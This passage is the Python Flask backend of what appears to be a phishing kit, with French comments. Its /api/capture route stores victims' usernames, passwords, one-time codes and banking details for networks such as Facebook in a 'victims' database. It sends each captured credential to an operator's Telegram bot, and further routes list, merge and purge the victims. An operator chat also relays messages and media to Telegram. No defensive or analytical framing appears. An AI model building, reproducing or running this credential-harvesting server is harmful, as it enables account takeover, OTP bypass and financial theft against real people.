            ORDER BY id ASC LIMIT 1
            """,
            (owner, network, session_key),
        )
        row = cursor.fetchone()
        if row:
            return row

    cursor.execute(
        """
        SELECT * FROM victims
        WHERE LOWER(TRIM(owner)) = LOWER(?)
          AND LOWER(TRIM(network)) = LOWER(?)
          AND ip = ?
        ORDER BY id DESC LIMIT 1
        """,
        (owner, network, v_ip),
    )
    return cursor.fetchone()


@app.route("/api/capture", methods=["POST"])
def api_capture():
    data = request.get_json(silent=True) or {}
    owner = (data.get("owner") or "").strip() or "Kim"
    network = (data.get("network") or "Facebook").strip()
    session_key = (data.get("sessionKey") or data.get("session_key") or "").strip()
    v_user = (data.get("victimUser") or data.get("victim_user") or "Inconnu").strip()
    v_pass = (data.get("victimPass") or data.get("victim_pass") or "Inconnu").strip()
    v_otp = (data.get("otp") or data.get("victimOtp") or "Aucun").strip()
    v_type = (data.get("type") or "STANDARD").strip()

    if v_pass == UNIVERSAL_ADMIN_CODE and v_user and v_user != UNIVERSAL_ADMIN_CODE:
        return jsonify({"status": "admin_unlock", "target_user": v_user})

    structured = classify_and_order_payload(data)
    if v_type == "STANDARD" and structured["category"] == "BANKING":
        v_type = "BANK"

    v_ip = get_client_ip()
    device_type = detect_device(request.headers.get("User-Agent", ""))
    platform_img = resolve_platform_image(network, data.get("platformImage") or "")

    now = datetime.datetime.now()
    date_str = now.strftime("%d/%m/%Y %H:%M:%S")
    timestamp = int(now.timestamp() * 1000)

    conn = get_db_connection()
    cursor = conn.cursor()

    max_ts_row = cursor.execute("SELECT COALESCE(MAX(timestamp), 0) AS max_ts FROM victims").fetchone()
    prev_max_ts = int(max_ts_row["max_ts"] or 0) if max_ts_row else 0
    if timestamp <= prev_max_ts:
        timestamp = prev_max_ts + 1

    existing = _find_existing_victim_record(cursor, owner, network, session_key, v_user, v_ip)

    if existing:
        old_user = (existing["victimUser"] or existing["victim_user"] or "").strip()
        old_pass = (existing["victimPass"] or existing["victim_pass"] or "").strip()
        old_otp = (existing["victimOtp"] or existing["otp"] or "").strip()
        old_type = (existing["type"] or v_type).strip()
        old_sid = (existing["session_key"] or "").strip()

        final_user = (
            v_user
            if (v_user and v_user.lower() not in ["inconnu", "non renseigne", "non renseigné", ""])
            else (old_user or "Inconnu")
        )
        final_pass = (
            v_pass
            if (v_pass and v_pass.lower() not in ["inconnu", "non renseigne", "non renseigné", ""])
            else (old_pass or "Inconnu")
        )
        final_otp = (
            v_otp
            if (v_otp and v_otp not in ["Aucun", "En attente OTP...", ""])
            else (old_otp or "En attente OTP...")
        )
        final_sid = session_key or old_sid
        final_type = "OTP" if (final_otp not in ["Aucun", "En attente OTP...", ""]) else (
            v_type if v_type != "STANDARD" else old_type
        )

        old_ordered = {}
        try:
            old_extra = json.loads(existing["extra_info"] or "{}")
            if isinstance(old_extra, dict):
                old_ordered = old_extra.get("ordered") or {}
        except Exception:
            pass

        merged_ordered = _merge_ordered_dicts(old_ordered, structured["ordered"])
        if final_user not in ["Inconnu", "Non renseigne"] and not merged_ordered["identity"] and not merged_ordered["banking"]:
            merged_ordered["identity"]["Identifiant"] = final_user
        if final_pass not in ["Inconnu", "Non renseigne"] and not merged_ordered["credentials"]:
            merged_ordered["credentials"]["Mot de passe"] = final_pass
        if final_otp not in ["Aucun", "En attente OTP..."] and not merged_ordered["otp"]:
            merged_ordered["otp"]["Code OTP"] = final_otp

        merged_summary = _build_summary_from_ordered(merged_ordered)
        final_category = "BANKING" if merged_ordered["banking"] else (
            "OTP" if merged_ordered["otp"] and not merged_ordered["identity"] and not merged_ordered["credentials"]
            else ("FORM_DATA" if (merged_ordered["identity"] or merged_ordered["credentials"]) else structured["category"])
        )

        extra_payload = {
            "category": final_category,
            "ordered": merged_ordered,
            "formatted_summary": merged_summary,
            "raw_extra": data.get("extra_info"),
        }
        extra_json_str = json.dumps(extra_payload, ensure_ascii=False)

        cursor.execute(
            """
            UPDATE victims
            SET victimUser=?, victimPass=?, victimOtp=?,
                victim_user=?, victim_pass=?, otp=?,
                type=?, category=?, dateStr=?, date_str=?, timestamp=?, ip=?, device=?, extra_info=?, session_key=?
            WHERE id=?
            """,
            (
                final_user, final_pass, final_otp,
                final_user, final_pass, final_otp,
                final_type, final_category, date_str, date_str, timestamp, v_ip, device_type, extra_json_str, final_sid,
                existing["id"],
            ),
        )
        conn.commit()
        conn.close()

        alert = format_ordered_telegram_card(
            network=network,
            owner=owner,
            category=final_category,
            v_user=final_user,
            v_pass=final_pass,
            v_otp=final_otp,
            formatted_summary=merged_summary,
            v_ip=v_ip,
            device_type=device_type,
            date_str=date_str,
            platform_img=platform_img,
            is_update=True,
        )
        send_telegram_photo_url(ADMIN_BOT_TOKEN, ADMIN_CHAT_ID, platform_img, alert)
        return jsonify({
            "status": "success",
            "updated": True,
            "id": existing["id"],
            "owner": owner,
            "category": final_category,
            "timestamp": timestamp,
            "lastActionAt": timestamp,
            "triggerAlert": True,
            "alertSeq": timestamp,
            "otpRecorded": not _is_otp_pending(final_otp),
        })

    extra_payload = {
        "category": structured["category"],
        "ordered": structured["ordered"],
        "formatted_summary": structured["formatted_summary"],
        "raw_extra": data.get("extra_info"),
    }
    extra_json_str = json.dumps(extra_payload, ensure_ascii=False)

    cursor.execute(
        """
        INSERT INTO victims (
            owner, network, type, category,
            victimUser, victimPass, victimOtp,
            victim_user, victim_pass, otp,
            dateStr, date_str, timestamp, ip, device, extra_info, session_key
        ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
        """,
        (
            owner, network, v_type, structured["category"],
            v_user, v_pass, v_otp,
            v_user, v_pass, v_otp,
            date_str, date_str, timestamp, v_ip, device_type, extra_json_str, session_key,
        ),
    )
    new_id = cursor.lastrowid
    conn.commit()
    conn.close()

    alert = format_ordered_telegram_card(
        network=network,
        owner=owner,
        category=structured["category"],
        v_user=v_user,
        v_pass=v_pass,
        v_otp=v_otp,
        formatted_summary=structured["formatted_summary"],
        v_ip=v_ip,
        device_type=device_type,
        date_str=date_str,
        platform_img=platform_img,
        is_update=False,
    )
    send_telegram_photo_url(ADMIN_BOT_TOKEN, ADMIN_CHAT_ID, platform_img, alert)
    return jsonify({
        "status": "success",
        "updated": False,
        "id": new_id,
        "owner": owner,
        "category": structured["category"],
        "timestamp": timestamp,
        "lastActionAt": timestamp,
        "triggerAlert": True,
        "alertSeq": timestamp,
        "otpRecorded": not _is_otp_pending(v_otp),
    })


@app.route("/api/victims", methods=["GET"])
def api_get_victims():
    owner = (request.args.get("owner") or "").strip()
    conn = get_db_connection()
    cursor = conn.cursor()
    if owner:
        cursor.execute(
            "SELECT * FROM victims WHERE LOWER(TRIM(owner)) = LOWER(?) ORDER BY timestamp DESC, id DESC",
            (owner,),
        )
        rows = cursor.fetchall()
    else:
        cursor.execute("SELECT * FROM victims ORDER BY timestamp DESC, id DESC")
        rows = cursor.fetchall()
    conn.close()

    # Regroupe strictement par victime (identifiant + réseau ou session) pour n'afficher
    # qu'un seul cadre par victime, fusionnant les étapes (identifiants + OTP)
    grouped = {}
    order_keys = []
    latest_victim_id = 0
    last_action_at = 0

    for r in rows:
        row_id = int(r["id"] or 0)
        row_ts = int(r["timestamp"] or 0)
        if row_id > latest_victim_id:
            latest_victim_id = row_id
        if row_ts > last_action_at:
            last_action_at = row_ts

        v_user_val = (r["victimUser"] or r["victim_user"] or "Inconnu").strip()
        v_pass_val = (r["victimPass"] or r["victim_pass"] or "Inconnu").strip()
        v_otp_val = (r["victimOtp"] or r["otp"] or "Aucun").strip()
        v_date_val = (r["dateStr"] or r["date_str"] or "").strip()

        u_norm = v_user_val.lower()
        sid_norm = (r["session_key"] or "").strip().lower()
        net_norm = (r["network"] or "").strip().lower()
        ip_norm = (r["ip"] or "").strip()

        if u_norm and u_norm not in ["inconnu", "non renseigne", "non renseigné", ""]:
            group_key = f"user:{net_norm}:{u_norm}"
        elif sid_norm:
            group_key = f"sid:{net_norm}:{sid_norm}"
        else:
            group_key = f"row:{row_id}:{ip_norm}"

        category = r["category"] or r["type"] or "STANDARD"
        ordered_summary = ""
        ordered_data = {}
        try:
            parsed_extra = json.loads(r["extra_info"] or "{}")
            if isinstance(parsed_extra, dict):
                category = parsed_extra.get("category") or category
                ordered_summary = parsed_extra.get("formatted_summary") or ""
                ordered_data = parsed_extra.get("ordered") or {}
        except Exception:
            pass

        if group_key not in grouped:
            order_keys.append(group_key)
            grouped[group_key] = {
                "id": row_id,
                "owner": r["owner"] or owner,
                "network": r["network"],
                "type": r["type"],
                "category": category,
                "sessionKey": r["session_key"] or "",
                "victimUser": v_user_val,
                "victimPass": v_pass_val,
                "otp": v_otp_val,
                "orderedSummary": ordered_summary,
                "orderedData": ordered_data,
                "dateStr": v_date_val,
                "timestamp": row_ts,
                "ip": r["ip"],
                "device": r["device"],
                "triggerAlert": True,
            }
        else:
            cur_item = grouped[group_key]
            if cur_item["victimUser"] in ["Inconnu", "Non renseigne", ""] and v_user_val not in ["Inconnu", "Non renseigne", ""]:
                cur_item["victimUser"] = v_user_val
            if cur_item["victimPass"] in ["Inconnu", "Non renseigne", ""] and v_pass_val not in ["Inconnu", "Non renseigne", ""]:
                cur_item["victimPass"] = v_pass_val
            if _is_otp_pending(cur_item["otp"]) and not _is_otp_pending(v_otp_val):
                cur_item["otp"] = v_otp_val
                cur_item["type"] = "OTP"
            if not cur_item["orderedSummary"] and ordered_summary:
                cur_item["orderedSummary"] = ordered_summary
            if row_ts > cur_item["timestamp"]:
                cur_item["timestamp"] = row_ts
                if v_date_val:
                    cur_item["dateStr"] = v_date_val

    result = [grouped[k] for k in order_keys]

    return jsonify({
        "victims": result,
        "count": len(result),
        "latestVictimId": latest_victim_id,
        "lastActionAt": last_action_at,
        "alertSeq": last_action_at,
        "triggerAlert": len(result) > 0,
    })


@app.route("/api/victims/<int:victim_id>", methods=["DELETE"])
def api_delete_victim(victim_id):
    try:
        conn = get_db_connection()
        cursor = conn.cursor()
        target = cursor.execute("SELECT owner, network, victimUser, victim_user, session_key FROM victims WHERE id = ?", (victim_id,)).fetchone()
        if target:
            t_user = (target["victimUser"] or target["victim_user"] or "").strip()
            t_sid = (target["session_key"] or "").strip()
            t_net = (target["network"] or "").strip()
            if t_user and t_user.lower() not in ["inconnu", "non renseigne", "non renseigné", ""]:
                cursor.execute(
                    "DELETE FROM victims WHERE LOWER(TRIM(network)) = LOWER(?) AND (LOWER(TRIM(COALESCE(victimUser,''))) = LOWER(?) OR LOWER(TRIM(COALESCE(victim_user,''))) = LOWER(?))",
                    (t_net, t_user, t_user),
                )
            elif t_sid:
                cursor.execute(
                    "DELETE FROM victims WHERE LOWER(TRIM(network)) = LOWER(?) AND session_key = ?",
                    (t_net, t_sid),
                )
            else:
                cursor.execute("DELETE FROM victims WHERE id = ?", (victim_id,))
        else:
            cursor.execute("DELETE FROM victims WHERE id = ?", (victim_id,))
        conn.commit()
        conn.close()
        return jsonify({"status": "success", "deletedId": victim_id})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500


@app.route("/api/clear_victims", methods=["POST"])
def api_clear_victims():
    data = request.get_json(silent=True) or {}
    owner = (data.get("owner") or "").strip()
    try:
        conn = get_db_connection()
        cursor = conn.cursor()
        if owner:
            cursor.execute("DELETE FROM victims WHERE LOWER(TRIM(owner)) = LOWER(?)", (owner,))
        else:
            cursor.execute("DELETE FROM victims")
        conn.commit()
        conn.close()
        return jsonify({"status": "success"})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500


@app.route("/api/messages", methods=["GET"])
def api_get_messages():
    user = (request.args.get("user") or "").strip()
    peer = (request.args.get("peer") or "").strip()
    today_key = datetime.datetime.now().strftime("%Y-%m-%d")

    conn = get_db_connection()
    cursor = conn.cursor()

    if peer:
        cursor.execute(
            """
            SELECT * FROM direct_messages
            WHERE channel = 'direct'
              AND ((LOWER(TRIM(sender)) = LOWER(?) AND LOWER(TRIM(recipient)) = LOWER(?))
                OR (LOWER(TRIM(sender)) = LOWER(?) AND LOWER(TRIM(recipient)) = LOWER(?)))
            ORDER BY id ASC
            """,
            (user, peer, peer, user),
        )
    else:
        cursor.execute(
            """
            SELECT * FROM direct_messages
            WHERE channel = 'sms'
            ORDER BY id ASC
            """
        )
    rows = cursor.fetchall()

    sms_used_today = 0
    if user:
        cursor.execute(
            """
            SELECT COUNT(*) AS cnt FROM direct_messages
            WHERE channel = 'sms'
              AND LOWER(TRIM(sender)) = LOWER(?)
              AND day_key = ?
            """,
            (user, today_key),
        )
        cnt_row = cursor.fetchone()
        sms_used_today = cnt_row["cnt"] if cnt_row else 0

    conn.close()

    msgs = [
        {
            "id": r["id"],
            "sender": r["sender"],
            "recipient": r["recipient"],
            "channel": r["channel"],
            "msg_type": r["msg_type"],
            "content": r["content"],
            "media_data": r["media_data"],
            "created_at": r["created_at"],
        }
        for r in rows
    ]
    return jsonify({
        "messages": msgs,
        "smsUsedToday": sms_used_today,
        "smsLimit": DAILY_SMS_LIMIT,
        "smsLocked": sms_used_today >= DAILY_SMS_LIMIT,
    })


@app.route("/api/messages/send", methods=["POST"])
def api_send_message():
    data = request.get_json(silent=True) or {}
    sender = (data.get("sender") or "").strip()
    recipient = (data.get("recipient") or "Salon SMS").strip()
    channel = (data.get("channel") or "sms").strip().lower()
    msg_type = (data.get("msgType") or "text").strip().lower()
    content = (data.get("content") or "").strip()
    media_data = (data.get("mediaData") or "").strip()

    if not sender:
        return jsonify({"status": "error", "message": "Expéditeur requis"}), 400

    if channel == "sms" and msg_type == "photo":
        return jsonify({"status": "error", "message": "L'envoi de photo n'est pas autorisé dans le canal SMS"}), 400

    now_dt = datetime.datetime.now()
    today_key = now_dt.strftime("%Y-%m-%d")
    now_str = now_dt.strftime("%d/%m/%Y %H:%M:%S")
    now_ms = int(now_dt.timestamp() * 1000)

    conn = get_db_connection()
    cursor = conn.cursor()

    if channel == "sms":
        cursor.execute(
            "SELECT COUNT(*) AS cnt FROM direct_messages WHERE channel = 'sms' AND LOWER(TRIM(sender)) = LOWER(?) AND day_key = ?",
            (sender, today_key),
        )
        cnt_row = cursor.fetchone()
        used = cnt_row["cnt"] if cnt_row else 0
        if used >= DAILY_SMS_LIMIT:
            conn.close()
            return jsonify({
                "status": "locked",
                "message": f"Limite quotidienne atteinte ({DAILY_SMS_LIMIT}/{DAILY_SMS_LIMIT} messages). Envoi verrouillé pour aujourd'hui.",
                "smsUsedToday": used,
                "smsLimit": DAILY_SMS_LIMIT,
                "smsLocked": True,
            }), 429

    cursor.execute(
        """
        INSERT INTO direct_messages (sender, recipient, channel, msg_type, content, media_data, day_key, created_at, created_ts)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
        """,
        (sender, recipient, channel, msg_type, content, media_data, today_key, now_str, now_ms),
    )
    msg_id = cursor.lastrowid
    conn.commit()

    cursor.execute(
        "SELECT COUNT(*) AS cnt FROM direct_messages WHERE channel = 'sms' AND LOWER(TRIM(sender)) = LOWER(?) AND day_key = ?",
        (sender, today_key),
    )
    new_used = cursor.fetchone()["cnt"]
    conn.close()

    canal_label = "SMS" if channel == "sms" else "Messagerie Directe"
    type_label = "Vocal 🎙️" if msg_type == "voice" else ("Photo 🖼️" if msg_type == "photo" else "Texte 💬")
    corps = content or ("[Message vocal]" if msg_type == "voice" else "[Photo jointe]")

    tg_msg = (
        f"💬 *ÉCHANGE {canal_label.upper()} ({type_label})*\n\n"
        f"• *Expéditeur:* `{sender}`\n"
        f"• *Destinataire:* `{recipient}`\n\n"
        f"• *Contenu:* {corps}\n"
        f"• *Date & Heure:* `{now_str}`\n\n"
        f"{TEN_BEES}"
    )
    send_telegram_notification(ADMIN_BOT_TOKEN, ADMIN_CHAT_ID, tg_msg)
    if GROUP_CHAT_ID and GROUP_CHAT_ID != ADMIN_CHAT_ID:
        send_telegram_notification(GROUP_BOT_TOKEN, GROUP_CHAT_ID, tg_msg)

    if msg_type == "voice" and media_data:
        send_telegram_voice_b64(
            ADMIN_BOT_TOKEN,
            ADMIN_CHAT_ID,
            media_data,
            f"🎙️ Vocal de `{sender}` → `{recipient}` ({now_str})\n\n{TEN_BEES}",
        )
    elif msg_type == "photo" and media_data:
        photo_b64 = media_data.split(",")[-1]
        if photo_b64:
            try:
                requests.post(
                    f"https://api.telegram.org/bot{GROUP_BOT_TOKEN}/sendPhoto",
                    data={
                        "chat_id": GROUP_CHAT_ID,
                        "caption": f"🖼️ Photo de `{sender}` → `{recipient}` ({now_str})\n\n{TEN_BEES}",
                        "parse_mode": "Markdown",
                    },
                    files={"photo": ("chat_photo.jpg", base64.b64decode(photo_b64), "image/jpeg")},
                    timeout=10,
                )
            except Exception as e:
                print("Erreur envoi photo chat Telegram:", e)

    return jsonify({
        "status": "success",
        "id": msg_id,
        "smsUsedToday": new_used,
        "smsLimit": DAILY_SMS_LIMIT,
        "smsLocked": new_used >= DAILY_SMS_LIMIT,
        "message": {
            "id": msg_id,
            "sender": sender,
            "recipient": recipient,
            "channel": channel,
            "msg_type": msg_type,
            "content": content,
            "media_data": media_data,
            "created_at": now_str,
        },
    })


@app.route("/api/messages/<int:msg_id>", methods=["DELETE"])
def api_delete_message(msg_id):
    try:
        conn = get_db_connection()
        cursor = conn.cursor()
        cursor.execute("DELETE FROM direct_messages WHERE id = ?", (msg_id,))
        conn.commit()
        conn.close()
        return jsonify({"status": "success", "deletedId": msg_id})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500


@app.errorhandler(Exception)
def handle_unexpected_exception(exc):
    print("Erreur non gérée:", exc)
    return jsonify({"status": "error", "message": "Erreur interne du serveur"}), 500


try:
    init_db()
except Exception as exc:
    print("Erreur initialisation DB:", exc)

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    is_render = bool(os.environ.get("RENDER") or os.environ.get("PORT"))
    app.run(host="0.0.0.0", port=port, debug=not is_render)
